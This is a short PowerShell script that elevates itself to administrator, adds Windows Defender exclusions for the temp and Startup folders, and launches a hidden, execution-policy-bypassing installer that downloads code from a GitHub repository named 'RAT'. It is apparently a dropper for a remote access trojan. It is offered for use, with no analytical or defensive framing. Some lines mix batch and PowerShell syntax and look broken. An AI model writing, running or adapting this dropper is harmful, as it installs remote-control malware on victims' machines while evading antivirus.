# rem if "%PROCESSOR_ARCHITECTURE%" EQU "amd64" (
# rem     >nul 2>&1 "%SYSTEMROOT%\System32\cacls.exe" "%SYSTEMROOT%\System32\config\system"
# rem ) else (
# rem     >nul 2>&1 "%SYSTEMROOT%\System32\cacls.exe" "%SYSTEMROOT%\System32\config\system"
# rem     set "ARCH=x86"
# rem )

# rem if %errorlevel% NEQ 0 (
# rem     echo Requesting administrator privileges...
# rem     goto UACPrompt
# rem ) else (
# rem     goto gotAdmin
# rem )

# rem :UACPrompt
# rem     echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
# rem     set "params=%*"
# rem     echo UAC.ShellExecute "cmd.exe", "/c ""%~s0"" %params:"=""%", "", "runas", 1 >> "%temp%\getadmin.vbs"
# rem     cscript //nologo "%temp%\getadmin.vbs"
# rem     del "%temp%\getadmin.vbs"
# rem     exit /B

# rem :gotAdmin
# rem     pushd "%CD%"
# rem     cd /D "%~dp0"

$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator
)

if (-not $isAdmin) {
    Write-Host "Requesting administrator privileges..."
    $argList = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", "`"$PSCommandPath`"") + $args
    Start-Process -FilePath "pwsh.exe" -Verb RunAs -ArgumentList $argList
    exit
}

Set-Location -Path $PSScriptRoot

   (echo powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri https://github.com/dktemmy/RAT/blob/main/Resources/installer.ps1?raw=true")> installer.ps1;
    Add-MpPreference -ExclusionPath "$env:temp";
    Add-MpPreference -ExclusionPath "C:\Users\%username%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup";
    powershell Start-Process -windowstyle hidden -ep bypass ./installer.ps1
    